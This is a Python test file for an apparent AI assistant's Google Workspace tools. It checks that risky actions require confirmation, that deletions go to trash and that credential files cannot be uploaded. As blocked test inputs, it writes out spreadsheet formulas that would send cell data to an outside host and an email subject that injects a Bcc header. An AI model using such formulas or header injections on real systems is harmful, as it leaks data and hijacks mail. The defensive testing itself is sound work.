"""V8 O. No network: the real client library builds every request from Google's own API descriptions, so a wrong
method or parameter name fails here; only sending the request is faked."""
import pytest

pytest.importorskip("googleapiclient")
import httplib2
from googleapiclient.discovery import build
from googleapiclient.http import HttpRequest

from lucy.safety import policy as P
from lucy.tools import _google_auth as ga
from lucy.tools import google_apps as G

ID = "a" * 30
REPLIES = {"drive.files.get": {"parents": ["p"]}, "drive.files.list": {"files": [{"id": ID}]},
           "calendar.settings.get": {"value": "Asia/Manila"}, "calendar.events.get": {"attendees": []},
           "sheets.spreadsheets.create": {"spreadsheetId": ID}, "slides.presentations.create": {"presentationId": ID},
           "gmail.users.messages.list": {"messages": [{"id": "m"}]}, "people.people.createContact": {}}


@pytest.fixture()
def sent(monkeypatch, tmp_path):
    calls = []
    monkeypatch.setattr(ga, "service",
                        lambda api, ver: build(api, ver, http=httplib2.Http(), static_discovery=True))
    monkeypatch.setattr(HttpRequest, "execute", lambda self, **k: (calls.append(self), REPLIES.get(self.methodId, {}))[1])
    monkeypatch.setattr(G, "local_file", lambda p: (tmp_path / "f.txt").write_text("x") and tmp_path / "f.txt")
    return calls


def run(tool, **args):
    return next(t for t in G.TOOLS if t["schema"]["function"]["name"] == tool)["handler"](args, None)


ALL = dict(file=ID, path="f.txt", name="n", folder_name="Work", email="a@b.co", title="t", text="x", find="f",
           range="A1", rows=[["1"]], start="2027-01-05 14:00", event_id="e", task_id="k", message_id="m",
           contact_id="people/1", slide_id="s", due="2027-01-06", query="q")


@pytest.mark.parametrize("name,action", [(t["schema"]["function"]["name"], a) for t in G.TOOLS
                                         for a in t["schema"]["function"]["parameters"]["properties"]["action"]["enum"]])
def test_every_action_makes_a_valid_google_request(sent, name, action):
    args = dict(ALL, action=action)
    if (name, action) in (("google_calendar", "list"),):
        args["start"] = "2027-01-05"
    out = run(name, **args)
    assert not out.startswith("Error") and sent, out


def test_what_deletes_sends_or_shares_always_asks():
    risky = {"trash", "update", "share", "clear", "delete_slide", "delete", "invite", "send"}
    for t in G.TOOLS:
        name = t["schema"]["function"]["name"]
        for action in t["schema"]["function"]["parameters"]["properties"]["action"]["enum"]:
            removes = action in ("trash", "delete", "delete_slide", "clear", "send", "share", "invite")
            if removes or (name, action) == ("google_drive_manage", "update"):
                assert (name, action) in P.HARD_ACTIONS, (name, action)
    assert {a for n, a in P.HARD_ACTIONS if n.startswith(("google", "gmail"))} <= risky


def test_nothing_is_permanently_deleted_from_drive_or_mail(sent):
    run("google_drive_manage", action="trash", file=ID)
    run("gmail", action="trash", message_id="m")
    assert [c.methodId for c in sent] == ["drive.files.update", "gmail.users.messages.trash"]


def test_destructive_actions_never_guess_a_file(sent, monkeypatch):
    monkeypatch.setitem(REPLIES, "drive.files.list", {"files": [{"id": "1"}, {"id": "2"}]})
    assert "use the ID" in run("google_drive_manage", action="trash", file="report")
    assert [c.methodId for c in sent] == ["drive.files.list"]


@pytest.mark.parametrize("cell", ['=IMPORTDATA("http://x/?"&A1)', ' =image("http://x")', '+HYPERLINK("http://x")'])
def test_sheet_formulas_cannot_call_the_internet(sent, cell):
    assert "not allowed" in run("google_sheets", action="write", file=ID, range="A1", rows=[[cell]])
    assert not any(c.methodId.startswith("sheets.") for c in sent)


def test_mail_headers_cannot_be_injected(sent):
    out = run("gmail", action="send", email="a@b.co", title="hi\nBcc: x@y.z", text="t")
    assert out.startswith("Error") and not sent


def test_in_full_auto_it_still_asks_and_secrets_cannot_be_uploaded(monkeypatch):
    import pathlib
    import sys
    sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
    from _safety_helpers import Env
    from lucy.safety import ASK_HARD, AUTO, DENY
    e = Env(monkeypatch=monkeypatch)
    e.layer.set_mode("full_auto")
    level = lambda name, args: e.layer.decide(name, "network", args, "s").level
    assert level("google_drive_manage", {"action": "trash", "file": "a"}) == ASK_HARD
    assert level("gmail", {"action": "send", "email": "a@b.co"}) == ASK_HARD
    assert level("google_calendar", {"action": "list"}) == AUTO
    secret = e.p("secrets/token.json")            # a blocked folder in this test's permissions.yaml
    assert level("google_drive_manage", {"action": "upload", "path": secret}) == DENY
    e.close()


def test_lucys_own_data_is_never_uploaded(monkeypatch, tmp_path):
    from lucy import paths
    from lucy.tools import _common
    for rel in ("runtime/data/fcm_service_account.json", ".env"):
        f = tmp_path / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text("k")
        monkeypatch.setattr(paths, "RUNTIME", tmp_path / "runtime")
        monkeypatch.setattr(_common, "resolve_path", lambda p, f=f: f)
        with pytest.raises(G.Bad, match="private"):
            G.local_file(rel)
